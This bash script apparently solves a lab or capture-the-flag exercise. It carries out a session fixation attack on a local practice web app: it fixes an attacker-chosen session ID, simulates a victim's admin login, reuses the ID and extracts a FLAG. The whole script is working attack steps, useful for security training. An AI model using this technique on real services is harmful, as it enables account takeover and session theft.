#!/usr/bin/env bash
# 28 Session fixation from a Kali terminal: the app adopts ?sid=; the victim (simulated with its own cookie jar)
# logs in with our ID; we reuse the same ID.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
T=http://localhost:5000; V=/tmp/wk/victim.jar; rm -f $V
curl -si "$T/fix/start?sid=attacker-chosen-123" | grep -i 'set-cookie'
curl -s -c $V -b $V "$T/fix/start?sid=attacker-chosen-123" >/dev/null
curl -s -c $V -b $V -X POST -d user=admin -d 'password=admin-Pa55!' $T/fix/login | jq -c .
echo "[*] victim's SID after login: $(awk '$6=="SID"{print $7}' $V)"
curl -s -b 'SID=attacker-chosen-123' $T/fix/profile | tee /tmp/wk/w28; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w28 | head -1)"
